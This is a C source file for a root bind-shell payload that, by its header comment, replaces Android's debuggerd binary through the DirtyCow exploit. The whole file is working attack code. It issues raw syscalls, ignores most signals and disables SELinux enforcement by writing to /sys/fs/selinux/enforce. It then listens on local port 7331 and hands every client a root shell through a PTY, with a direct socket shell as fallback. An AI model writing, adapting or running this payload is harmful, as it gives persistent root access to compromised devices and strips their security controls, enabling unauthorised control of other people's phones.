/* Root bind shell with PTY - replaces debuggerd via DirtyCow.
 * Listens on 127.0.0.1:7331, spawns /system/bin/sh with PTY per connection. */

#define SYS_exit       1
#define SYS_fork       2
#define SYS_read       3
#define SYS_write      4
#define SYS_open       5
#define SYS_close      6
#define SYS_waitpid    7
#define SYS_execve     11
#define SYS_chmod      15
#define SYS_ioctl      54
#define SYS_dup2       63
#define SYS_setsid     66
#define SYS_sigaction  67
#define SYS_umask      60
#define SYS_socketcall 102
#define SYS_poll       168
#define SYS_pause      29

#define O_RDWR   2
#define O_WRONLY 1
#define O_CREAT  0x40
#define O_TRUNC  0x200
#define AF_INET  2
#define SOCK_STREAM 1
#define SOL_SOCKET 1
#define SO_REUSEADDR 2
#define SIG_IGN  1
#define WNOHANG  1
#define POLLIN   1
#define POLLHUP  16
#define POLLERR  8

#define TIOCGPTN    0x80045430
#define TIOCSPTLCK  0x40045431
#define TIOCSCTTY   0x540E

#define PORT 7331

static inline long sc1(long nr, long a) {
    long r; asm volatile("int $0x80":"=a"(r):"a"(nr),"b"(a):"memory"); return r;
}
static inline long sc2(long nr, long a, long b) {
    long r; asm volatile("int $0x80":"=a"(r):"a"(nr),"b"(a),"c"(b):"memory"); return r;
}
static inline long sc3(long nr, long a, long b, long c) {
    long r; asm volatile("int $0x80":"=a"(r):"a"(nr),"b"(a),"c"(b),"d"(c):"memory"); return r;
}

struct sockaddr_in { unsigned short family; unsigned short port; unsigned long addr; char zero[8]; };
struct pollfd { int fd; short events; short revents; };

static int num_to_str(unsigned int n, char *buf) {
    char tmp[12]; int i = 0;
    if (n == 0) { buf[0] = '0'; return 1; }
    while (n > 0) { tmp[i++] = '0' + (n % 10); n /= 10; }
    int len = i;
    for (int j = 0; j < len; j++) buf[j] = tmp[len-1-j];
    return len;
}

static void handle_client(int cfd) {
    /* Open PTY master */
    int master = sc2(SYS_open, (long)"/dev/ptmx", O_RDWR);
    if (master < 0) goto fallback;

    /* Get slave number and unlock */
    unsigned int ptn = 0;
    sc3(SYS_ioctl, master, TIOCGPTN, (long)&ptn);
    int zero = 0;
    sc3(SYS_ioctl, master, TIOCSPTLCK, (long)&zero);

    /* Build /dev/pts/N path */
    char pts_path[32];
    int pos = 0;
    const char *prefix = "/dev/pts/";
    while (prefix[pos]) { pts_path[pos] = prefix[pos]; pos++; }
    pos += num_to_str(ptn, pts_path + pos);
    pts_path[pos] = 0;

    int pid = sc1(SYS_fork, 0);
    if (pid == 0) {
        /* Child: attach to PTY slave */
        sc1(SYS_close, master);
        sc1(SYS_close, cfd);
        sc1(SYS_setsid, 0);

        int slave = sc2(SYS_open, (long)pts_path, O_RDWR);
        if (slave < 0) sc1(SYS_exit, 1);
        sc3(SYS_ioctl, slave, TIOCSCTTY, 0);

        sc2(SYS_dup2, slave, 0);
        sc2(SYS_dup2, slave, 1);
        sc2(SYS_dup2, slave, 2);
        if (slave > 2) sc1(SYS_close, slave);

        long argv[3];
        argv[0] = (long)"/system/bin/sh";
        argv[1] = (long)"-";
        argv[2] = 0;
        long envp[5];
        envp[0] = (long)"PATH=/sbin:/system/sbin:/system/bin:/system/xbin";
        envp[1] = (long)"HOME=/";
        envp[2] = (long)"TERM=linux";
        envp[3] = (long)"PS1=root# ";
        envp[4] = 0;
        sc3(SYS_execve, (long)"/system/bin/sh", (long)argv, (long)envp);
        sc1(SYS_exit, 127);
    }

    /* Parent: relay socket ↔ PTY master */
    {
        char buf[4096];
        struct pollfd pfd[2];
        pfd[0].fd = cfd;    pfd[0].events = POLLIN;
        pfd[1].fd = master;  pfd[1].events = POLLIN;

        while (1) {
            pfd[0].revents = 0; pfd[1].revents = 0;
            if (sc3(SYS_poll, (long)pfd, 2, -1) < 0) break;
            if (pfd[0].revents & POLLIN) {
                int n = sc3(SYS_read, cfd, (long)buf, 4096);
                if (n <= 0) break;
                sc3(SYS_write, master, (long)buf, n);
            }
            if (pfd[1].revents & POLLIN) {
                int n = sc3(SYS_read, master, (long)buf, 4096);
                if (n <= 0) break;
                sc3(SYS_write, cfd, (long)buf, n);
            }
            if ((pfd[0].revents | pfd[1].revents) & (POLLHUP|POLLERR)) break;
        }
    }
    sc1(SYS_close, master);
    sc1(SYS_close, cfd);
    sc3(SYS_waitpid, pid, 0, 0);
    return;

fallback:
    /* No PTY: direct socket shell (no prompt) */
    {
        int pid2 = sc1(SYS_fork, 0);
        if (pid2 == 0) {
            sc1(SYS_setsid, 0);
            sc2(SYS_dup2, cfd, 0);
            sc2(SYS_dup2, cfd, 1);
            sc2(SYS_dup2, cfd, 2);
            sc1(SYS_close, cfd);
            long argv[2] = {(long)"/system/bin/sh", 0};
            sc3(SYS_execve, (long)"/system/bin/sh", (long)argv, 0);
            sc1(SYS_exit, 127);
        }
        sc1(SYS_close, cfd);
        sc3(SYS_waitpid, pid2, 0, 0);
    }
}

void _start(void) {
    struct { unsigned long handler, flags, restorer, mask; } sa = { SIG_IGN, 0, 0, 0 };
    for (int sig = 1; sig <= 15; sig++) {
        if (sig == 9) continue;
        sc3(SYS_sigaction, sig, (long)&sa, 0);
    }
    sc1(SYS_umask, 0);

    int efd = sc2(SYS_open, (long)"/sys/fs/selinux/enforce", O_WRONLY);
    if (efd >= 0) { sc3(SYS_write, efd, (long)"0", 1); sc1(SYS_close, efd); }

    long a[6];
    a[0] = AF_INET; a[1] = SOCK_STREAM; a[2] = 0;
    int sfd = sc2(SYS_socketcall, 1, (long)a);
    if (sfd < 0) goto fail;

    int one = 1;
    a[0] = sfd; a[1] = SOL_SOCKET; a[2] = SO_REUSEADDR; a[3] = (long)&one; a[4] = 4;
    sc2(SYS_socketcall, 14, (long)a);

    struct sockaddr_in addr;
    addr.family = AF_INET;
    addr.port = (PORT >> 8) | ((PORT & 0xFF) << 8);
    addr.addr = 0x0100007F;
    for (int i = 0; i < 8; i++) addr.zero[i] = 0;

    a[0] = sfd; a[1] = (long)&addr; a[2] = 16;
    if (sc2(SYS_socketcall, 2, (long)a) < 0) goto fail;

    a[0] = sfd; a[1] = 4;
    if (sc2(SYS_socketcall, 4, (long)a) < 0) goto fail;

    while (1) {
        sc3(SYS_waitpid, -1, 0, WNOHANG);
        a[0] = sfd; a[1] = 0; a[2] = 0;
        int cfd = sc2(SYS_socketcall, 5, (long)a);
        if (cfd < 0) continue;

        int pid = sc1(SYS_fork, 0);
        if (pid == 0) {
            sc1(SYS_close, sfd);
            handle_client(cfd);
            sc1(SYS_exit, 0);
        }
        sc1(SYS_close, cfd);
    }

fail:
    while(1) sc1(SYS_pause, 0);
}
